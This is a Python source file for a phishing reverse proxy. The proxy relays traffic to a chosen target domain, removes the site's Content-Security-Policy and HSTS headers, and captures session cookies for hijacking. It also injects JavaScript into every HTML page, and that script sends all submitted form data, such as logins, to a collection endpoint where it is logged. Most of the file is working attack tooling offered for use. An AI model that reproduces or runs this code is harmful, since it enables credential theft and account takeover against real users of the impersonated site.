"""Main phishing proxy server."""
import asyncio
import ssl
import threading
import logging
from aiohttp import web, ClientSession
from aiohttp.client_exceptions import ClientError
from typing import Optional

from .hijacker import SessionHijacker
from .ssl import create_ssl_context

logger = logging.getLogger(__name__)

class PhishingProxy:
    def __init__(self, target_domain: str, listen_port: int = 443, ssl_cert: Optional[str] = None,
                 mode: str = 'reverse_proxy',
                 content_adapter=None, fingerprint_gen=None, spa_handler=None,
                 mobile_emulator=None, ws_mitm=None):
        self.target_domain = target_domain
        self.port = listen_port
        self.ssl_context = create_ssl_context(ssl_cert) if ssl_cert else None
        self.mode = mode
        self.content_adapter = content_adapter
        self.fingerprint_gen = fingerprint_gen
        self.spa_handler = spa_handler
        self.mobile_emulator = mobile_emulator
        self.ws_mitm = ws_mitm
        self.hijacker = SessionHijacker()
        self._app = web.Application()
        self._app.router.add_route('*', '/{path:.*}', self._handle)
        self._app.router.add_post('/__capture', self._capture)
        self._app.router.add_post('/__spa_route', self._handle_spa_route)
        self._runner = None
        self._loop = None
        self._thread = None

    async def _handle(self, request: web.Request) -> web.Response:
        if self.mode == 'reverse_proxy':
            return await self._handle_reverse_proxy(request)
        else:
            return web.Response(status=501, text="Dynamic clone not implemented")

    async def _handle_reverse_proxy(self, request: web.Request) -> web.Response:
        async with ClientSession() as session:
            try:
                headers = {k: v for k, v in request.headers.items() if k.lower() not in ('host', 'content-length')}
                async with session.request(
                    method=request.method,
                    url=f"http://{self.target_domain}{request.path_qs}",
                    headers=headers,
                    data=await request.read()
                ) as resp:
                    response_headers = dict(resp.headers)
                    response_headers.pop('Content-Security-Policy', None)
                    response_headers.pop('Strict-Transport-Security', None)
                    
                    if 'set-cookie' in resp.headers:
                        self.hijacker.capture_cookie(resp.headers['set-cookie'])
                    
                    body = await resp.read()
                    if 'text/html' in response_headers.get('content-type', ''):
                        html = body.decode('utf-8', errors='ignore')
                        html = self._inject_payload(html)
                        body = html.encode('utf-8')
                    
                    return web.Response(
                        status=resp.status,
                        headers=response_headers,
                        body=body
                    )
            except ClientError as e:
                logger.error("Proxy error: %s", e)
                return web.Response(status=500, text="Internal server error")

    def _inject_payload(self, html: str) -> str:
        payload = """
        <script>
        document.addEventListener('submit', function(e) {
            var data = new FormData(e.target);
            var obj = {};
            for (var [key, val] of data.entries()) obj[key] = val;
            fetch('/__capture', {
                method: 'POST',
                body: JSON.stringify(obj),
                headers: {'Content-Type': 'application/json'}
            });
        });
        </script>
        """
        return html.replace('</body>', payload + '</body>')

    async def _capture(self, request: web.Request) -> web.Response:
        data = await request.json()
        self.hijacker.store_captured_data(data)
        logger.info("Captured data: %s", data)
        return web.Response(status=200)

    async def _handle_spa_route(self, request: web.Request) -> web.Response:
        return web.Response(status=200)

    def run(self):
        """Run proxy in a separate thread."""
        self._loop = asyncio.new_event_loop()
        asyncio.set_event_loop(self._loop)
        
        async def start():
            self._runner = web.AppRunner(self._app)
            await self._runner.setup()
            site = web.TCPSite(self._runner, '0.0.0.0', self.port, ssl_context=self.ssl_context)
            await site.start()
            logger.info("Proxy listening on port %s", self.port)
            await asyncio.Event().wait()  # wait forever
        
        try:
            self._loop.run_until_complete(start())
        except KeyboardInterrupt:
            pass
        finally:
            if self._runner:
                self._loop.run_until_complete(self._runner.cleanup())
            self._loop.close()

    def run_in_thread(self):
        """Run proxy in a background thread."""
        self._thread = threading.Thread(target=self.run, daemon=True)
        self._thread.start()

    def stop(self):
        """Stop the proxy."""
        if self._loop:
            self._loop.call_soon_threadsafe(self._loop.stop)
        if self._thread:
            self._thread.join(timeout=5)
